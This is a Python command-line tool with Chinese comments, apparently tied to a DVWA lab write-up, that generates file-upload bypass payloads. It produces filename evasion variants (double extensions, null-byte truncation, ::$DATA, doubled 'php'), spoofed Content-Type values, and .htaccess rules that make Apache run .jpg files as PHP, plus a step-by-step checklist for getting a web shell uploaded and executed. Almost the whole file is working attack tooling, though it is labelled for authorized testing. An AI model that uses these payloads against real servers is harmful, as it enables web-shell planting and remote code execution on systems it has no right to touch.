#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""文件上传绕过 payload 生成器（配套 web/upload-dvwa.md）

功能：
  names  生成文件名绕过变体（大小写/双写/空字节/特殊后缀/点号空格）
  types  列出常见 Content-Type 伪装值
  htaccess 生成 .htaccess 解析绕过示例

用法：
  python upload_bypass_kit.py names -f shell.php
  python upload_bypass_kit.py types
  python upload_bypass_kit.py htaccess

仅用于授权测试。纯标准库。
"""
import argparse


def cmd_names(args):
    name, _, ext = args.filename.rpartition(".")
    name = name or "shell"
    ext = ext or "php"
    variants = [
        ("原样",            f"{name}.{ext}"),
        ("大小写",          f"{name}.{ext.upper()}"),
        ("双扩展名",        f"{name}.{ext}.jpg"),
        ("点号+空格(Win)",  f"{name}.{ext}. "),
        ("末尾点号(Win)",   f"{name}.{ext}."),
        ("空字节截断",      f"{name}.{ext}%00.jpg"),
        ("双写绕过",        f"{name}.pphphp"),        # 过滤器删 php 后剩 php
        ("::$DATA(Win)",    f"{name}.{ext}::$DATA"),
        ("空格前缀",        f" {name}.{ext}"),
        ("换行混入",        f"{name}.{ext}\n.jpg"),
        ("可解析替代后缀",  f"{name}.phtml" if ext == "php" else f"{name}.php5"),
    ]
    print(f"[*] 基准文件名: {args.filename}\n")
    print(f"{'手法':<18} 生成文件名")
    print("-" * 50)
    for k, v in variants:
        print(f"{k:<18} {v!r}")
    print(f"""
[!] 绕过是分层的，按顺序试：
    1. 前端 JS 校验   -> 抓包改包即可
    2. Content-Type    -> types 子命令看伪装值
    3. 后缀黑名单     -> 上表变体 + 可解析替代后缀（服务器要能解析才行）
    4. 文件头检查     -> 加对应文件头（GIF89a / PNG 头）
    5. 重命名/二次渲染 -> 竞争上传、图片马
    上传后一定要访问到并解析执行才算成功，"上传成功"提示不算。""")


def cmd_types(_args):
    types = [
        ("图片伪装",   "image/png"),
        ("图片伪装",   "image/jpeg"),
        ("图片伪装",   "image/gif"),
        ("空 Content-Type", ""),
        ("畸形类型",   "image/png, application/x-php"),
    ]
    print("常见 Content-Type 伪装值（抓包替换上传请求的 Content-Type）：\n")
    for k, v in types:
        print(f"  {k:<16} {v!r}")


def cmd_htaccess(_args):
    print("""Apache .htaccess 解析绕过（把 jpg 当 PHP 执行，上传前先把后缀过滤摸清）：

  文件名: .htaccess
  内容:
      AddType application/x-httpd-php .jpg
      # 或针对 Apache 2.4:
      <FilesMatch "\\\\.jpg$">
          SetHandler application/x-httpd-php
      </FilesMatch>

  然后正常上传 shell.jpg（内容是 PHP），访问即执行。

[!] 前提：目标是 Apache 且 AllowOverride 开着；Nginx 不吃 .htaccess 这套。""")


def main():
    ap = argparse.ArgumentParser(description="文件上传绕过生成器（仅授权测试）")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("names", help="文件名绕过变体")
    p.add_argument("-f", "--filename", default="shell.php")
    p.set_defaults(func=cmd_names)

    p = sub.add_parser("types", help="Content-Type 伪装值")
    p.set_defaults(func=cmd_types)

    p = sub.add_parser("htaccess", help=".htaccess 解析绕过示例")
    p.set_defaults(func=cmd_htaccess)

    args = ap.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
